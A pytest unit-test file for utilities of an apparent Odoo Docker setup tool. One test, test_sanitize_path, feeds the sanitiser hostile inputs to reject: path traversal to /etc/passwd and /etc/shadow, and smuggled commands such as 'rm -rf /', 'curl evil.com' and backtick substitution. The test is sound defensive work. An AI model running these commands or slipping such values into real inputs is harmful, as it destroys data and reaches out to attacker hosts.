"""Unit tests for utility functions."""
import pytest
import os
from pathlib import Path
from unittest.mock import Mock, patch, mock_open
import sys

# Add src to path
sys.path.insert(0, str(Path(__file__).parent.parent.parent / 'src'))

from utils import (
    validate_port,
    check_docker_installed,
    check_docker_compose_installed,
    validate_docker_compose_file,
    get_free_ports,
    sanitize_path,
    get_os_type,
    create_directory_structure,
    check_system_requirements
)


class TestUtils:
    """Test utility functions."""

    @pytest.mark.unit
    def test_validate_port_valid(self):
        """Test valid port validation."""
        valid_ports = ['1', '80', '443', '8080', '8069', '65535']
        for port in valid_ports:
            assert validate_port(port) is True

    @pytest.mark.unit
    def test_validate_port_invalid(self):
        """Test invalid port validation."""
        invalid_ports = ['0', '65536', 'abc', '', None, '-1', '8080.5']
        for port in invalid_ports:
            assert validate_port(port) is False

    @pytest.mark.unit
    @patch('subprocess.run')
    def test_check_docker_installed_yes(self, mock_run):
        """Test Docker installation check - installed."""
        mock_run.return_value = Mock(returncode=0)
        assert check_docker_installed() is True

    @pytest.mark.unit
    @patch('subprocess.run')
    def test_check_docker_installed_no(self, mock_run):
        """Test Docker installation check - not installed."""
        mock_run.return_value = Mock(returncode=1)
        assert check_docker_installed() is False

    @pytest.mark.unit
    @patch('subprocess.run')
    def test_check_docker_installed_not_found(self, mock_run):
        """Test Docker installation check - command not found."""
        mock_run.side_effect = FileNotFoundError()
        assert check_docker_installed() is False

    @pytest.mark.unit
    @patch('subprocess.run')
    def test_check_docker_compose_installed(self, mock_run):
        """Test docker-compose installation check."""
        # Test docker-compose available
        mock_run.return_value = Mock(returncode=0)
        installed, command = check_docker_compose_installed()
        assert installed is True
        assert command == 'docker-compose'

        # Test docker compose (new style) available
        mock_run.side_effect = [FileNotFoundError(), Mock(returncode=0)]
        installed, command = check_docker_compose_installed()
        assert installed is True
        assert command == 'docker compose'

        # Test neither available
        mock_run.side_effect = [FileNotFoundError(), FileNotFoundError()]
        installed, command = check_docker_compose_installed()
        assert installed is False
        assert command == ''

    @pytest.mark.unit
    def test_validate_docker_compose_file(self, temp_dir):
        """Test docker-compose file validation."""
        # Valid file
        valid_file = Path(temp_dir) / 'docker-compose.yml'
        valid_content = """
version: '2'
services:
  db:
    image: postgres:17
"""
        valid_file.write_text(valid_content)
        is_valid, error = validate_docker_compose_file(str(valid_file))
        assert is_valid is True
        assert error is None

        # Invalid YAML
        invalid_file = Path(temp_dir) / 'invalid.yml'
        invalid_content = """
version: '2'
services:
  db:
    image: postgres:17
    invalid yaml here
"""
        invalid_file.write_text(invalid_content)
        is_valid, error = validate_docker_compose_file(str(invalid_file))
        assert is_valid is False
        assert 'YAML parsing error' in error

        # Missing services
        no_services_file = Path(temp_dir) / 'no_services.yml'
        no_services_content = """
version: '2'
"""
        no_services_file.write_text(no_services_content)
        is_valid, error = validate_docker_compose_file(str(no_services_file))
        assert is_valid is False
        assert 'No services defined' in error

        # Non-existent file
        is_valid, error = validate_docker_compose_file('/non/existent/file.yml')
        assert is_valid is False
        assert 'File not found' in error

    @pytest.mark.unit
    @patch('socket.socket')
    def test_get_free_ports(self, mock_socket_class):
        """Test finding free ports."""
        mock_socket = Mock()
        mock_socket_class.return_value = mock_socket

        # Simulate ports 8000 and 8001 are free
        mock_socket.connect_ex.side_effect = [1, 1, 0, 1]  # 1 = free, 0 = in use

        ports = get_free_ports(start_port=8000, count=2)
        assert len(ports) == 2
        assert 8000 in ports
        assert 8001 in ports

    @pytest.mark.unit
    def test_sanitize_path(self):
        """Test path sanitization."""
        # Valid paths
        assert sanitize_path('/tmp/odoo') is not None
        assert sanitize_path('relative/path') is not None

        # Dangerous paths
        assert sanitize_path('../../../etc/passwd') is None
        assert sanitize_path('/etc/shadow') is None
        assert sanitize_path('path; rm -rf /') is None
        assert sanitize_path('path && curl evil.com') is None
        assert sanitize_path('path`whoami`') is None
        assert sanitize_path('') is None
        assert sanitize_path(None) is None

    @pytest.mark.unit
    @patch('platform.system')
    def test_get_os_type(self, mock_system):
        """Test OS type detection."""
        # macOS
        mock_system.return_value = 'Darwin'
        assert get_os_type() == 'macos'

        # Linux
        mock_system.return_value = 'Linux'
        assert get_os_type() == 'linux'

        # Unknown
        mock_system.return_value = 'Windows'
        assert get_os_type() == 'unknown'

    @pytest.mark.unit
    def test_create_directory_structure(self, temp_dir):
        """Test directory structure creation."""
        base_path = Path(temp_dir) / 'test_odoo'

        # Create structure
        assert create_directory_structure(str(base_path)) is True

        # Check directories exist
        assert (base_path / 'postgresql').exists()
        assert (base_path / 'addons').exists()
        assert (base_path / 'etc').exists()
        assert (base_path / 'logs').exists()

        # Test with existing directories (should still succeed)
        assert create_directory_structure(str(base_path)) is True

    @pytest.mark.unit
    @patch('utils.check_docker_installed')
    @patch('utils.check_docker_compose_installed')
    @patch('shutil.disk_usage')
    def test_check_system_requirements(self, mock_disk, mock_compose, mock_docker):
        """Test system requirements check."""
        # All requirements met
        mock_docker.return_value = True
        mock_compose.return_value = (True, 'docker-compose')
        mock_disk.return_value = Mock(free=10 * 1024**3)  # 10GB free

        with patch('psutil.virtual_memory') as mock_memory:
            mock_memory.return_value = Mock(available=4 * 1024**3)  # 4GB available
            requirements = check_system_requirements()

        assert requirements['docker'] is True
        assert requirements['docker_compose'] is True
        assert requirements['disk_space'] is True
        assert requirements['memory'] is True

        # Some requirements not met
        mock_docker.return_value = False
        mock_compose.return_value = (False, '')
        mock_disk.return_value = Mock(free=1 * 1024**3)  # 1GB free

        with patch('psutil.virtual_memory') as mock_memory:
            mock_memory.return_value = Mock(available=1 * 1024**3)  # 1GB available
            requirements = check_system_requirements()

        assert requirements['docker'] is False
        assert requirements['docker_compose'] is False
        assert requirements['disk_space'] is False
        assert requirements['memory'] is False